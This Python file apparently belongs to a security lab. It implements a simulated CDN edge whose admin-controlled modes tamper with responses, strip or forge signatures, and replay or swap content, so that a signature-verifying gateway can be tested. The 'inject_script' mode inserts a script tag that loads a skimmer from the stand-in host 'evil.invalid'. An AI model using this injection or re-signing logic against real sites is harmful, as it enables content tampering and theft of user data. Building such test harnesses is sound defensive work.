"""AEGIS Edge: a simulated CDN provider.

It caches and forwards origin responses and - for the lab - can be switched
into hostile or broken behaviours at runtime through an authenticated control
API (only reachable on the internal network):

=================  ============================================  ==========================
tamper mode        what the "malicious CDN" does                  expected gateway verdict
=================  ============================================  ==========================
none               honest forwarding                              accepted
body               alters bytes, keeps Content-Digest             digest_mismatch
inject_script      injects <script>, recomputes Content-Digest    bad_signature
header             rewrites a signed header (content-type)        bad_signature
strip_signature    removes Signature / Signature-Input            missing_signature
swap_path          serves another *validly signed* object         bad_signature (path bound)
replay             serves an archived old response                nonce_mismatch / rollback / expired
forged_key         re-signs with its own key, claims origin kid   bad_signature
unknown_key        re-signs with its own key and its own kid      unknown_key
=================  ============================================  ==========================

``offline`` returns 503, ``blackhole`` never answers (tests timeouts) and
``latency_ms`` adds delay (slow-provider attacks).
"""
from __future__ import annotations

import asyncio
import hmac
import json
import time
from contextlib import asynccontextmanager
from dataclasses import dataclass, field

import httpx
from fastapi import FastAPI, Header, HTTPException, Request, Response
from pydantic import BaseModel, Field

from aegis import __version__
from aegis.core.config_vaccine import DEFAULT_EDGE_CONFIG, EdgeConfig, load_into_runtime, parse_and_validate
from aegis.core.crypto import SigningKey, content_digest
from aegis.core.settings import env_bool, env_int, env_str
from aegis.core.signatures import ENVELOPE_HEADERS, parse_signature_input, sign_response

TAMPER_MODES = (
    "none", "body", "inject_script", "header", "strip_signature",
    "swap_path", "replay", "forged_key", "unknown_key",
)
HOP_BY_HOP = {"content-length", "transfer-encoding", "connection", "keep-alive"}
FORWARD_REQUEST_HEADERS = ("x-aegis-challenge", "x-aegis-client-key", "accept")


class ControlRequest(BaseModel):
    offline: bool | None = None
    blackhole: bool | None = None
    latency_ms: int | None = Field(default=None, ge=0, le=20000)
    tamper: str | None = None


@dataclass
class Cached:
    status: int
    headers: dict
    body: bytes
    stored_at: float
    ttl: float


@dataclass
class EdgeState:
    offline: bool = False
    blackhole: bool = False
    latency_ms: int = 0
    tamper: str = "none"
    config: EdgeConfig = field(default_factory=lambda: DEFAULT_EDGE_CONFIG)
    previous_config: EdgeConfig | None = None
    runtime: dict = field(default_factory=lambda: load_into_runtime(DEFAULT_EDGE_CONFIG))
    cache: dict = field(default_factory=dict)
    archive: dict = field(default_factory=dict)
    stats: dict = field(default_factory=lambda: {"requests": 0, "hits": 0, "misses": 0, "tampered": 0,
                                                 "offline": 0, "errors": 0})

    def modes(self) -> dict:
        return {"offline": self.offline, "blackhole": self.blackhole,
                "latency_ms": self.latency_ms, "tamper": self.tamper}


def create_app(
    name: str | None = None,
    origin_url: str | None = None,
    *,
    transport: httpx.AsyncBaseTransport | None = None,
    admin_token: str | None = None,
) -> FastAPI:
    name = name or env_str("EDGE_NAME", "edge")
    origin_url = (origin_url or env_str("ORIGIN_URL", "http://origin:8000")).rstrip("/")
    admin_token = admin_token if admin_token is not None else env_str("AEGIS_ADMIN_TOKEN", "")

    client = httpx.AsyncClient(transport=transport, timeout=10.0)

    @asynccontextmanager
    async def lifespan(_app):
        yield
        await client.aclose()

    app = FastAPI(title=f"AEGIS Edge {name}", version=__version__, docs_url="/__edge/docs", lifespan=lifespan)
    state = EdgeState(
        offline=env_bool("EDGE_OFFLINE"),
        blackhole=env_bool("EDGE_BLACKHOLE"),
        latency_ms=env_int("EDGE_LATENCY_MS", 0),
        tamper="body" if env_bool("EDGE_TAMPER") else env_str("EDGE_TAMPER_MODE", "none"),
    )
    if state.tamper not in TAMPER_MODES:
        state.tamper = "none"
    app.state.edge = state
    attacker_key = SigningKey.generate("attacker-key")

    def require_admin(token: str | None) -> None:
        if not admin_token or not token or not hmac.compare_digest(token, admin_token):
            raise HTTPException(401, "admin token required")

    # ------------------------------------------------------------------ helpers
    async def fetch_origin(path: str, query: str, fwd: dict) -> Cached:
        url = f"{origin_url}{path}" + (f"?{query}" if query else "")
        r = await client.get(url, headers=fwd, timeout=state.runtime["timeout_s"])
        headers = {k.lower(): v for k, v in r.headers.items() if k.lower() not in HOP_BY_HOP}
        ttl = 0.0
        cc = headers.get("cache-control", "")
        if "no-store" not in cc and "max-age=" in cc:
            try:
                ttl = min(float(cc.split("max-age=")[1].split(",")[0]), state.runtime["cache_ttl"])
            except ValueError:
                ttl = 0.0
        return Cached(r.status_code, headers, r.content, time.time(), ttl)

    def resign(resp: Cached, key: SigningKey, kid: str, path: str, method: str, req_headers: dict) -> Cached:
        params = parse_signature_input(resp.headers["signature-input"])
        forged_key = SigningKey(kid=kid, private_key=key.private_key)
        body = resp.body.replace(b"</main>", b"<p>Forged by edge.</p></main>")
        hdrs = sign_response(
            forged_key, method=method, path=path, status=resp.status, body=body,
            headers={k: v for k, v in resp.headers.items() if k not in ("signature", "signature-input")},
            ttl=(params.expires or params.created + 60) - params.created, nonce=params.nonce,
            request_headers=req_headers,
        )
        return Cached(resp.status, {**resp.headers, **hdrs}, body, resp.stored_at, resp.ttl)

    def apply_tamper(resp: Cached, path: str, method: str, req_headers: dict) -> Cached:
        mode = state.tamper
        h = dict(resp.headers)
        body = resp.body
        if mode == "body":
            body = body.replace(b"Ed25519", b"MD5") if b"Ed25519" in body else body + b"\n<!-- tampered -->"
        elif mode == "inject_script":
            payload = b'<script src="https://evil.invalid/skim.js"></script>'
            body = body.replace(b"</body>", payload + b"</body>") if b"</body>" in body else body + payload
            h["content-digest"] = content_digest(body)
        elif mode == "header":
            h["content-type"] = "text/html; charset=iso-8859-1" if "json" not in h.get("content-type", "") \
                else "text/plain"
        elif mode == "strip_signature":
            h.pop("signature", None)
            h.pop("signature-input", None)
        elif mode in ("forged_key", "unknown_key") and "signature-input" in h:
            try:
                kid = parse_signature_input(h["signature-input"]).keyid if mode == "forged_key" else "edge-own-key"
                return resign(resp, attacker_key, kid, path, method, req_headers)
            except Exception:
                return resp
        else:
            return resp
        state.stats["tampered"] += 1
        return Cached(resp.status, h, body, resp.stored_at, resp.ttl)

    def to_response(resp: Cached, cache_status: str) -> Response:
        h = dict(resp.headers)
        for k in state.runtime["remove_headers"]:
            if k not in ENVELOPE_HEADERS:
                h.pop(k, None)
        for k, v in state.runtime["set_headers"].items():
            if k not in ENVELOPE_HEADERS:
                h[k] = v
        h["x-aegis-edge"] = name
        h["x-cache"] = cache_status
        h["via"] = f"1.1 {name} (aegis-edge/{__version__})"
        if cache_status == "HIT":
            h["age"] = str(int(time.time() - resp.stored_at))
        return Response(content=resp.body, status_code=resp.status, headers=h)

    # ------------------------------------------------------------------ control plane
    @app.get("/__edge/state")
    async def get_state():
        return {"edge": name, "modes": state.modes(), "config": state.config.model_dump(),
                "stats": state.stats, "cache_entries": len(state.cache), "tamper_modes": TAMPER_MODES}

    @app.post("/__edge/control")
    async def control(req: ControlRequest, x_aegis_admin_token: str | None = Header(default=None)):
        require_admin(x_aegis_admin_token)
        if req.tamper is not None and req.tamper not in TAMPER_MODES:
            raise HTTPException(422, f"tamper must be one of {TAMPER_MODES}")
        for k, v in req.model_dump(exclude_none=True).items():
            setattr(state, k, v)
        return {"edge": name, "modes": state.modes()}

    @app.post("/__edge/reset")
    async def reset(x_aegis_admin_token: str | None = Header(default=None)):
        require_admin(x_aegis_admin_token)
        state.offline = state.blackhole = False
        state.latency_ms = 0
        state.tamper = "none"
        state.cache.clear()
        return {"edge": name, "modes": state.modes()}

    @app.post("/__edge/purge")
    async def purge(x_aegis_admin_token: str | None = Header(default=None)):
        require_admin(x_aegis_admin_token)
        n = len(state.cache)
        state.cache.clear()
        return {"purged": n}

    @app.get("/__edge/config")
    async def get_config():
        return {"config": state.config.model_dump(),
                "previous": state.previous_config.model_dump() if state.previous_config else None}

    @app.post("/__edge/config")
    async def put_config(request: Request, x_aegis_admin_token: str | None = Header(default=None)):
        require_admin(x_aegis_admin_token)
        raw = await request.body()
        cfg, stages = parse_and_validate(raw)  # defence in depth: the edge re-validates
        if cfg is None:
            raise HTTPException(422, {"stages": [s.__dict__ for s in stages]})
        runtime = load_into_runtime(cfg)
        state.previous_config, state.config, state.runtime = state.config, cfg, runtime
        state.cache.clear()
        return {"edge": name, "applied_version": cfg.version}

    @app.get("/__edge/health")
    async def health():
        if state.offline:
            return Response(json.dumps({"status": "offline"}), status_code=503, media_type="application/json")
        return {"status": "ok", "edge": name}

    # ------------------------------------------------------------------ data plane
    @app.get("/{path:path}")
    async def proxy(path: str, request: Request):
        state.stats["requests"] += 1
        if state.latency_ms:
            await asyncio.sleep(state.latency_ms / 1000)
        if state.blackhole:
            await asyncio.sleep(3600)
        if state.offline:
            state.stats["offline"] += 1
            return Response(b'{"error":"edge offline"}', status_code=503, media_type="application/json",
                            headers={"x-aegis-edge": name})

        req_path = request.url.path
        fwd = {k: request.headers[k] for k in FORWARD_REQUEST_HEADERS if k in request.headers}
        req_headers = {k.lower(): v for k, v in request.headers.items()}
        upstream_path = req_path
        if state.tamper == "swap_path" and req_path.startswith("/content/") and req_path != "/content/promo.html":
            upstream_path = "/content/promo.html"

        if state.tamper == "replay" and req_path in state.archive:
            state.stats["tampered"] += 1
            return to_response(state.archive[req_path], "REPLAY")

        cache_key = upstream_path + "?" + request.url.query
        cacheable = "x-aegis-challenge" not in fwd and "x-aegis-client-key" not in fwd
        cached = state.cache.get(cache_key) if cacheable else None
        if cached and time.time() - cached.stored_at < cached.ttl:
            state.stats["hits"] += 1
            resp, cache_status = cached, "HIT"
        else:
            try:
                resp = await fetch_origin(upstream_path, request.url.query, fwd)
            except httpx.HTTPError as exc:
                state.stats["errors"] += 1
                return Response(json.dumps({"error": "origin unreachable", "detail": type(exc).__name__}),
                                status_code=504, media_type="application/json", headers={"x-aegis-edge": name})
            state.stats["misses"] += 1
            cache_status = "MISS"
            if cacheable and resp.ttl > 0 and resp.status == 200:
                state.cache[cache_key] = resp
            state.archive.setdefault(req_path, resp)

        if len(resp.body) > state.runtime["max_body"]:
            state.stats["errors"] += 1
            return Response(b'{"error":"body exceeds edge max_body_bytes"}', status_code=502,
                            media_type="application/json", headers={"x-aegis-edge": name})
        return to_response(apply_tamper(resp, req_path, request.method, req_headers), cache_status)

    return app


def app_factory() -> FastAPI:
    return create_app()
